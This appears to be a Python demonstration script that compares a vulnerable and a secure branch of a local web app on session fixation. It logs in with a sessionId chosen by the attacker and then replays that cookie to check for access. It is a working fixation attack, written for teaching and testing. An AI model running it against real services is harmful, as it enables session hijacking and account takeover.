#!/usr/bin/env python3
import json
import urllib.parse
import urllib.request
import http.cookiejar
from urllib.error import HTTPError


class DemoClient:
    def __init__(self, base_url):
        self.base_url = base_url.rstrip('/')
        self.cookie_jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cookie_jar)
        )

    def request(self, method, path, data=None, params=None):
        url = self.base_url + path
        if params:
            url += '?' + urllib.parse.urlencode(params)
        body = None
        headers = {'Accept': 'application/json'}
        if data is not None:
            body = json.dumps(data).encode('utf-8')
            headers['Content-Type'] = 'application/json'
        request = urllib.request.Request(url, data=body, headers=headers, method=method)
        try:
            response = self.opener.open(request)
            return response.getcode(), response.read().decode('utf-8')
        except HTTPError as e:
            return e.code, e.read().decode('utf-8')

    def get_cookie(self, name):
        for cookie in self.cookie_jar:
            if cookie.name == name:
                return cookie.value
        return None


def pretty(text):
    try:
        return json.dumps(json.loads(text), indent=2)
    except Exception:
        return text


def run_demo(base_url, branch_name):
    print(f'\n=== Demo for {branch_name} ({base_url}) ===')
    client = DemoClient(base_url)
    attacker_session_id = 'attacker_known_id_1234'

    code, body = client.request(
        'POST',
        '/api/auth/login',
        data={'username': 'testuser', 'password': 'password123'},
        params={'sessionId': attacker_session_id}
    )
    print(f'Login status: {code}')
    print('Login response:', pretty(body))

    session_cookie = client.get_cookie('sessionId')
    print(f'Session cookie after login: {session_cookie}')

    code, body = client.request('GET', '/api/auth/me')
    print(f'Access /api/auth/me with current cookie: {code}')
    print('Response:', pretty(body))

    return session_cookie


def replay_attacker_session(base_url, attacker_session_id):
    print(f'\n=== Attacker replay on secure branch ({base_url}) ===')
    client = DemoClient(base_url)
    cookie = http.cookiejar.Cookie(
        version=0,
        name='sessionId',
        value=attacker_session_id,
        port=None,
        port_specified=False,
        domain=urllib.parse.urlparse(base_url).hostname,
        domain_specified=True,
        domain_initial_dot=False,
        path='/',
        path_specified=True,
        secure=False,
        expires=None,
        discard=True,
        comment=None,
        comment_url=None,
        rest={},
        rfc2109=False
    )
    client.cookie_jar.set_cookie(cookie)
    code, body = client.request('GET', '/api/auth/me')
    print(f'Attacker replay status: {code}')
    print('Response:', pretty(body))


if __name__ == '__main__':
    print('Starting Session Fixation comparative demo...')
    vuln_cookie = run_demo('http://localhost:5002', 'Vulnerable branch')
    secure_cookie = run_demo('http://localhost:5003', 'Secure branch')

    print('\n=== Summary ===')
    print('Vulnerable branch session cookie:', vuln_cookie)
    print('Secure branch session cookie:', secure_cookie)
    print('Secure branch replay with attacker-controlled cookie:')
    replay_attacker_session('http://localhost:5003', 'attacker_known_id_1234')
